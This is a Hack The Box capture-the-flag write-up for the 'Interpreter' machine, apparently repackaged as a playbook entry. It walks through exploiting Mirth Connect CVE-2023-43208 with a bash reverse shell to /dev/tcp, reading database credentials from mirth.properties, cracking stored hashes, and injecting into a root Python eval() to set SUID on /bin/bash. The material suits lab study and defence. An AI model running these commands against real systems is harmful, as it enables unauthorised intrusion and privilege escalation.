# Interpreter

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C8B0B6CD11E0AE0C`
> Repository: momenbasel/htb-writeups
> Original path: machines/medium/Interpreter/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/medium/Interpreter/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** medium

## Description

Interpreter exposes NextGen Healthcare Mirth Connect vulnerable to CVE-2023-43208, an unauthenticated Java deserialization RCE caused by XStream consuming attacker-controlled XML on /api/users with no class allowlist. Foothold lands as mirth. The Mirth installation properties expose MySQL credentials, where a stored hash cracks to SSH for a low-privileged user. A locally-bound (port 54321) root-owned Python HTTP service contains a Channel handler with a vulnerable eval(), yielding root.

## Concept

Interpreter exposes NextGen Healthcare Mirth Connect vulnerable to CVE-2023-43208, an unauthenticated Java deserialization RCE caused by XStream consuming attacker-controlled XML on /api/users with no class allowlist. Foothold lands as mirth. The Mirth installation properties expose MySQL credentials, where a stored hash cracks to SSH for a low-privileged user. A locally-bound (port 54321) root-owned Python HTTP service contains a Channel handler with a vulnerable eval(), yielding root.

## Objective

Reproduce the documented solution for Interpreter and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- CVE-2023-43208: Mirth Connect pre-auth RCE via XStream deserialization
- Commons Collections gadget chain in XStream payload
- mirth.properties plaintext DB credentials
- MySQL hash extraction + offline cracking
- Localhost-bound root service enumeration
- Python eval() injection on user-controlled input
- Privilege escalation via in-process command execution

## Tools

nmap, curl, python, file, hashcat, git

## Phases

### exploitation: 2. CVE-2023-43208 - Pre-Auth RCE

/api/users accepts XML and deserializes via XStream without a whitelist. Public PoC: Listener returns shell as mirth.

```bash
git clone https://github.com/IHTeam-Sec/MirthRCE && cd MirthRCE
python3 exploit.py -t https://interpreter.htb:8443 \
  -c "bash -c 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1'"
```

**Expected:** returns shell as mirth.

### lateral_movement: 3. Lateral Movement

The stored hash format is salt-bracketed; crack with hashcat (Mirth uses PBKDF2-SHA256). Resulting cleartext is a password reused by a local user - SSH as that user.

```bash
grep -i 'database.*password\|database.url' /opt/mirthconnect/conf/mirth.properties
# database.url = jdbc:mysql://localhost:3306/mirthdb
# database.password = 

<REDACTED_SECRET> -u mirth -p mirthdb -e "SELECT name, password FROM users;"
```

### analysis: 4. Root via Python eval()

Enumerate root-owned localhost services: notif.py runs as root and parses a JSON body. The handler calls eval(payload['filter']) (or similar). Inject:

```bash
ss -ltnp | grep 'LISTEN.*127.0.0.1'
# 127.0.0.1:54321  python3 ... notif.py
```

### analysis: 4. Root via Python eval() (command 2)

Enumerate root-owned localhost services: notif.py runs as root and parses a JSON body. The handler calls eval(payload['filter']) (or similar). Inject:

```bash
curl -s http://127.0.0.1:54321/notify \
  -H 'Content-Type: application/json' \
  -d '{"filter":"__import__(\"os\").system(\"chmod +s /bin/bash\")"}'

/bin/bash -p
# euid=0
```

## Lessons Learned

- XStream-based deserialization is a serial offender (Mirth, Jenkins, OFBiz). Always check for unpatched versions when you see Java app servers.
- Mirth Connect mirth.properties is a classic post-foothold loot file.
- Localhost-only services are not safe just because they aren't externally bound - any user-context shell can reach them.
- eval() on JSON / query fields remains one of the highest-impact one-liners; greybox audits should grep \beval\b\( aggressively.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/medium/Interpreter/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/medium/Interpreter/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
